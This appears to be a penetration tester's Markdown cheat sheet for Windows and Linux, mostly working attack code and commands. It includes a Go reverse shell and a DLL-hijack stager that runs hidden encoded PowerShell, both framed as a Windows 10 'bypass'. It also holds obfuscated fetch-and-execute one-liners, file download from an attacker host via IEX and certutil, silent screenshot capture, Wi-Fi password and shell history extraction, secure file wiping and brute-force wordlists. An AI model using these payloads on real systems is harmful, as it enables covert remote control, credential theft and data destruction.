---
# the default layout is 'page'
icon: fas fa-subway
order: 6
---

-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

#  🖥️ Windows 10 Bypass With GO 
Exploitation Video Example [here...](https://youtu.be/zM8EVJdErsc?si=uGHzpHG8HMlHIfjZ)
### nano pwn.go
```elixir
package main
import ("os/exec"; "net"; "time")

func main() { 
        time.Sleep(2 * time.Second)
        c,_:= net.Dial("tcp", "192.168.x.x:443")
        cmd:= exec.Command("cmd")
        cmd.Stdin = c
        cmd.Stdout = c
        cmd.Stderr = c
        cmd.Run() 
}
```
### Compile it !
```elixir
# Simple one
GOOS=windows GOARCH=amd64 go build -o ms-pwn.exe pwn.go
# Gui Application
GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build -ldflags="-H windowsgui -s -w" -o ms-pwn.exe pwn.go
```
-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

#  🖥️ Windows 10 Bypass With C
### nano pwn.c
```elixir
#include <windows.h>
#include <stdio.h>
#include <wchar.h>

#pragma comment(linker, \
    "/export:DWriteCreateFactory=C:\\Windows\\System32\\DWrite.DWriteCreateFactory,@1")

static const wchar_t *kEnc = L"$Encoded-RAW-Data........";
static DWORD WINAPI StagerThread(LPVOID lpParam)
{
    (void)lpParam;

    /* CreateProcessW may modify the command-line buffer, so copy the
     * static literal into a writable local buffer. */
    wchar_t cmd[4096];
    _snwprintf_s(cmd, _countof(cmd), _TRUNCATE,
        L"powershell.exe -NoP -sta -NonI -W Hidden -Exec Bypass -Enc %ls",
        kEnc);

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    ZeroMemory(&pi, sizeof(pi));
    si.cb          = sizeof(si);
    si.dwFlags     = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    /* Fire-and-forget: do not wait for the child. */
    if (CreateProcessW(NULL, cmd, NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved)
{
    (void)lpReserved;

    switch (reason) {
    case DLL_PROCESS_ATTACH:
        /* Run once per process, not once per thread. */
        DisableThreadLibraryCalls(hModule);

        /* Do not block under the loader lock; hand off to a worker thread. */
        CreateThread(NULL, 0, StagerThread, NULL, 0, NULL);
        break;

    case DLL_PROCESS_DETACH:
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    default:
        break;
    }
    return TRUE;
}
```
simple dll code..
```elixir
#include <windows.h>

BOOL APIENTRY DllMain(
    HANDLE hModule,               // Handle to DLL module
    DWORD ul_reason_for_call,     // Reason for calling function
    LPVOID lpReserved             // Reserved
)
{
    switch (ul_reason_for_call)
    {
        case DLL_PROCESS_ATTACH:  // A process is loading the DLL.
            int i;
            i = system("cmd.exe");
            break;
        case DLL_THREAD_ATTACH:   // A process is creating a new thread.
            break;
        case DLL_THREAD_DETACH:   // A thread exits normally.
            break;
        case DLL_PROCESS_DETACH:  // A process unloads the DLL.
            break;
    }
    return TRUE;
}
```

### Compile it !
```elixir
# for x64
x86_64-w64-mingw32-gcc pwn.c --shared -o  ms-pwn.dll

# for x32
i686-w64-mingw32-gcc pwn.c -shared -o ms-pwn.dll
```

# 🎧 Destroying File Data
```elixir
# Windows
choco install sdelete
sdelete -p 7 -f -s "C:\Path\To\File"

# Linux
apt install shred
shred -n 7 -uvz "File_Path"   
```


# 🍿 Stablize Reverse shell
### script
```bash
script -q /dev/null
bash
Press --> Ctrl + Z
Hit  Enter Twice.
export TERM=xterm

# Fix font size Glitch
- Type in your terminal
stty -a
- Do in victim terminal
stty rows <value> cols <values>
```

### python3 or python
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
or
python -c 'import pty;pty.spawn("/bin/bash")'
Press --> Ctrl + Z
Hit Twice Enter.
export TERM=xterm

# Fix font size Glitch
- Type in your terminal
stty -a
- Do in victim terminal
stty rows <value> cols <values>
```

# 🔥 Fire Your Notepad.exe
```bash
# Daily Stuff
irm is.gd/Q2Katq | iex

# Open Stuff
Invoke-RestMethod is.gd/Q2Katq | Invoke-Expression

# Hide Stuff
& (gal ir?) is.gd/Q2Katq |& (gal i?x)
```

-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
# 📸 ShutOFF your webcam
This Required Admin Powers...
```bash
# ShutOFF your webcam
Disable-PnpDevice -InstanceId (Get-PnpDevice -Class Camera -Status OK).InstanceId -Confirm:$false

# Fireup Your webcam
Enable-PnpDevice -InstanceId (Get-PnpDevice -Class Camera -Status Error).InstanceId -Confirm:$false   
```

# 📽️ Screen Shot Tricks
```bash
# Just Start a Screen-clip
Start-Process ms-screenclip:
explorer ms-screenclip:
snippingtool /clip
Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.SendKeys]::SendWait('{PrtSc}')


# Silent Capture Screen Shot
Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $s=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds; $b=New-Object Drawing.Bitmap $s.Width,$s.Height; [Drawing.Graphics]::FromImage($b).CopyFromScreen(0,0,0,0,$b.Size); $b.Save("$([Environment]::GetFolderPath('Desktop'))\shot.png")

### Custom Path 
$p="C:\Custom\Path\shot.png"; New-Item -ItemType Directory -Force (Split-Path $p) > $null; Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $s=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds; $b=New-Object Drawing.Bitmap $s.Width,$s.Height; [Drawing.Graphics]::FromImage($b).CopyFromScreen(0,0,0,0,$b.Size); $b.Save($p)
```


# ⛄ Windows History's

### Powershell
Powershell stored history in 2 ways..

> Current PowerShell session History

```bash
Get-History   or    h   or   history
```

> Persistent History

```bash
# Print all users powershell History
type "c:\users\*\appdata\roaming\microsoft\windows\powershell\psreadline\ConsoleHost_history.txt"
Get-Content "c:\users\*\appdata\roaming\microsoft\windows\powershell\psreadline\ConsoleHost_history.txt"

# Open in Notepad
notepad $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Custom Experiments
type "c:\u*\*\appdata\r*\m*\w*\power*\p*\C*.t*"
```

### cmd
Cmd does't stores there history.But if you login to already running Current CMD window (Press ↑ (Up Arrow) or F7)

```bash
# Only work when you login as already running cmd session by user..
Press ↑ (Up Arrow) or F7
```

-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
# 🧶 Common Windows Thinks
```bash
[Directory Listing in Different Partitions] :-
dir C:\    or    dir D:\     or     dir E:\
dir C:\ -force
dir D:\ -force

[Defender Check] :-
(Get-Service windefend).Status
Get-MpComputerStatus
Get-MpComputerStatus | Select-Object AntivirusEnabled, RealTimeProtectionEnabled
Get-MpComputerStatus | findstr /I "AntivirusEnabled RealTimeProtectionEnabled ComputerID AMEngineVersion AMProductVersion"

[Password Policiy]:-
net accounts
net accounts /domain

```
# 🪙 Snatching Wifi 💰 Password
> Using Tool

[Download link](https://github.com/Alfex4936/Windows-WiFi-Extractor-Rust/releases/download/v1.0.2/wifi_viewer.exe)
```bash
wifi_viewer.exe
```

> Using Powershell

```bash
> netsh
> wlan
> show (show all capabilities)
> show profile (list all wifi profiles)
> show profile name="Profile_Name" key=clear
```
> Using CMD

```bash
> netsh wlan show profiles
> netsh wlan show profiles name="Profile_Name" key=clear  
```


-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

# 💭  Defender Exclusion Path Detection
[John Hammand Video ](https://youtu.be/fxO1V0mzePQ?si=DkA5820pjg2F47pV)
### Add Exclusion Path
```elixir
# Need Admin Priv
Search virus  ---> open it ---> click on Virus & Threat Protection ( Manage setting ) ----> Go at the End of the page ---> See the Exclusion ====> Now you can add or remove Paths.
```
## For ADMIN User
```elixir
(Get-MpPreference).ExclusionPath
```
## For Low Power User
```elixir
Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational" -FilterXPath "*[System[(EventID=5007)]]" | Where-Object { $_.Message -like "*exclusion*" } | Select-Object Message | FL
```

# 🐼 Get your Box IpAddress
## IPv4 Address
```elixir
curl ipinfo.io
powershell irm ipinfo.io
# list your all interfaces
Get-NetIPAddress -AddressFamily IPv4 |findstr /i ipaddress
```
## IPv6 Address
```elixir
powershell irm apip.cc/json
# list your all interfaces
Get-NetIPAddress -AddressFamily IPv6 |findstr /i ipaddress
```
### Get Internet Facing IPAddress
```elixir
$pubIPv4 = Invoke-RestMethod -Uri "https://api.ipify.org"
$pubipv4 = Invoke-RestMethod -Uri "https://ipinfo.io"

$pubIPv6 = Invoke-RestMethod -Uri "https://api64.ipify.org"

Write-Output "Your Public IPv4 Address : $pubIPv4"
Write-Output "Your Public IPv4 Address : $pubipv4"
Write-Output "Your Public IPv6 Address : $pubIPv6"
```
### One linear
```elixir
"Your IPv4 is: $(irm api.ipify.org)"; "Your IPv6 is: $(irm api64.ipify.org)"    # irm= invoke Rest Method
"Your IPv4 is: $(curl ipinfo.io)"

powershell -->  "Your IPV6 Address is leaked.. $(irm apip.cc/json)"
```

# 🗺️ linux Public Info Feteching
I can see your public information...
```bash
#!/bin/bash
echo -e  "Feteching Your Public IP Information....."
sleep 2
echo -e "[+] Prinitng your live Public Information  [apip.cc]"
curl -s https://apip.cc/json | jq . 
echo -e "[+] Prinitng your live Public Information  [ipinfo.io]"
curl -s https://ipinfo.io | jq .
echo "[*] Info feteched successfully!!"
```

-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

#  🗃️ File Transfer
```elixir
# 1. IEX DownloadString (Execute in memory)
IEX(New-Object Net.WebClient).DownloadString("http://$ip:$port/file")

# 2. curl (Windows 10+)
curl http://$ip:$port/file -o file

# 3. Invoke-WebRequest
powershell "iwr -Uri http://$ip:$port/file -OutFile C:\Windows\Temp\file"

# 4. NetExec (needs valid credentials)
nxc smb $ip -u '' -p '' --put-file file C:\Windows\Temp\file

# 5. PowerShell DownloadFile
powershell -c "(New-Object System.Net.WebClient).DownloadFile('http://$ip:$port/file','C:\Temp\file')"

# 6. Short version (iwr + IEX)
IEX(iwr 'http://$ip:$port/file' -UseBasicParsing)

# 7. Certutil
certutil -urlcache -split -f http://$ip:$port/file file
certutil -urlcache * delete

# 8. wget (PowerShell alias)
wget "http://$ip:$port/file" -OutFile "C:\Windows\Temp\file"

# 9. smbserver
impacket-smbserver share ./ -smb2support -user 0xmr -pass ''
or 
smbserver.py share ./ -smb2support -user 0xmr -pass ''

##  Copy to windows
net use \\$Attacker_IP\share /user:0xmr
copy \\$Attacker_IP\share\file C:\Temp\file

##  copy from windows
net use \\$Attacker_IP\share /user:0xmr
copy file_name \\$Attacker_IP\share

# 10. Download and Execution Both
powershell "iwr -Uri http://${YOUR_KALI_IP_ADDRESS}:$port/file -OutFile C:/Windows/Tasks/file; C:/Windows/Tasks/file"

powershell -NoProfile -Command "$ip='$Attacker_IP'; iwr http://$ip:$port/file -OutFile $env:TEMP\file; Get-Content $env:TEMP\file"
```

-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------

# 🛺 Some Python Automation...
```bash
# Used to Stable shell's
python3 -c "import pty; pty.spawn('/bin/bash')"

# Create Windows NTLM Password 
python3 -c "import hashlib; print(hashlib.new('md4', 'SuperSecureP@ssword'.encode('utf-16le')).digest().hex())"

# Common UTF-8 Formate
python3 -c "import hashlib; print(hashlib.new('md4', 'SuperSecureP@ssword'.encode('utf-8')).digest().hex())"   

# URL Encoding Think's
python3 -c "import urllib.parse; print(urllib.parse.quote('../'))"

# Encode Character's
python3 -c "from urllib.parse import quote; encode_username = quote('username_here'); print(encode_username)"   
```

# 📋 Wordlists
Resource [wordlists.assetnote.io](https://wordlists.assetnote.io/)

### Directory Brute Force Wordlists
```bash
# Core classics (high efficiency)
 /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
 /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt
 /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt
 /usr/share/wordlists/seclists/Discovery/Web-Content/raft-small-directories.txt          # ← hidden gem  
 /usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-files.txt
 /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-files.txt
 /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt

# Modern / high-hit additions
 /usr/share/wordlists/seclists/Discovery/Web-Content/api/api-endpoints.txt               # API heavy targets
 /usr/share/wordlists/seclists/Discovery/Web-Content/CMS/wordpress.txt                   # or specific CMS
 /usr/share/wordlists/seclists/Discovery/Web-Content/trickest-cms-wordlist.txt           # auto-updated CMS gem

# Assetnote (recommended for 2026 – fresher than static lists)
# Download: https://wordlists.assetnote.io/
 httparchive_directories.txt
 httparchive_files.txt
```

### vHosts Brute Force Wordlists
```bash
/usr/share/wordlists/seclists/Discovery/DNS/dns-Jhaddix.txt
/usr/share/wordlists/seclists/Discovery/DNS/shubs-subdomains.txt
/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt
/usr/share/wordlists/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt
/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt

# Hidden gems (very high efficiency)
 /usr/share/wordlists/seclists/Discovery/DNS/namelist.txt                      # short but deadly for vhosts
 /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt

# Assetnote (best for modern subdomains – monthly updated)
 commonspeak2_subdomains.txt   # or download the latest from wordlists.assetnote.io
```

### Parameter Brute Force Wordlists
```bash
# Must-Have #1 – Highest efficiency for most targets
/usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt

# Very strong complementary lists from SecLists
/usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-words-lowercase.txt
/usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-words-lowercase.txt
/usr/share/wordlists/seclists/Discovery/Web-Content/api/api-endpoints.txt          # Great for API parameter names too

# Assetnote – Best modern/fresh list (highly recommended in 2026)
# Download latest from: https://wordlists.assetnote.io/
httparchive_parameters_top_1m_2026_02_27.txt     # ~376k real-world parameters (replace with newest monthly version)
```


### Username Brute Force Wordlists
```bash
/usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt
/usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt
/usr/share/wordlists/seclists/Usernames/Honeypot-Captures/multiplesources-users-fabian-fingerle.de.txt
/usr/share/wordlists/seclists/Usernames/Names/names.txt
/usr/share/wordlists/seclists/Usernames/Names/malenames-usa-top1000.txt  or femalenames-usa-top1000.txt or forenames-india-top1000.txt or familynames-usa-top1000.txt

# Extra high-efficiency additions
 /usr/share/wordlists/seclists/Usernames/cirt-default-usernames.txt
 /usr/share/wordlists/seclists/Usernames/CommonAdminBase64.txt
```

### Password Brute Force Wordlists
```bash
 /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt
 /usr/share/wordlists/seclists/Passwords/Common-Credentials/500-worst-passwords.txt
 /usr/share/wordlists/seclists/Passwords/Common-Credentials/top-20-common-SSH-passwords.txt
 /usr/share/wordlists/seclists/Passwords/Common-Credentials/top_shortlist.txt
 /usr/share/wordlists/seclists/Passwords/Common-Credentials/xato-net-10-million-passwords-1000000.txt

 /usr/share/wordlists/seclists/Passwords/Default-Credentials/
   # windows-betterdefaultpasslist.txt
   # ssh-betterdefaultpasslist.txt
   # tomcat-betterdefaultpasslist.txt
   # vnc-betterdefaultpasslist.txt
   # default-passwords.txt               # ← very useful

# Hidden gem
 /usr/share/wordlists/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt
```


### Best Email Names Brute Force Wordlists
```bash
/usr/share/seclists/Fuzzing/email-top-100-domains.txt    (google.com yahhoo.com microsoft.in)...
 /usr/share/wordlists/seclists/Usernames/Honeypot-Captures/multiplesources-users-fabian-fingerle.de.txt
 /usr/share/wordlists/seclists/Usernames/Names/names.txt
 /usr/share/wordlists/seclists/Usernames/Names/forenames-india-top1000.txt
 /usr/share/wordlists/seclists/Usernames/Names/familynames-india.txt   # combine first + last


# bash -c 'while read name; do echo "${name,,}@target.com"; echo "${name// /.}@target.com"; done < Wordlist > emails.txt' 
# while read name; do echo "${name,,}@target.com"; echo "${name// /.}@target.com"; done <   Wordlist  > emails.txt
```


### LFI File Wordlists
```bash
# Absolute King for LFI – Highest hit rate
/usr/share/wordlists/seclists/Fuzzing/LFI/LFI-Jhaddix.txt

# Cleaner / lower noise variants
/usr/share/wordlists/seclists/Fuzzing/LFI/LFI-graceful.txt
/usr/share/wordlists/seclists/Fuzzing/LFI/LFI-LFISuite-pathtotest.txt

# Huge version (use only if you have time/bandwidth)
/usr/share/wordlists/seclists/Fuzzing/LFI/LFI-LFISuite-pathtotest-huge.txt

# Interesting files to test after finding LFI (Linux + Windows)
/usr/share/wordlists/seclists/Discovery/Web-Content/default-web-root-directory-linux.txt
/usr/share/wordlists/seclists/Discovery/Web-Content/default-web-root-directory-windows.txt
/usr/share/wordlists/seclists/Fuzzing/LFI/common-sensitive-files.txt
```
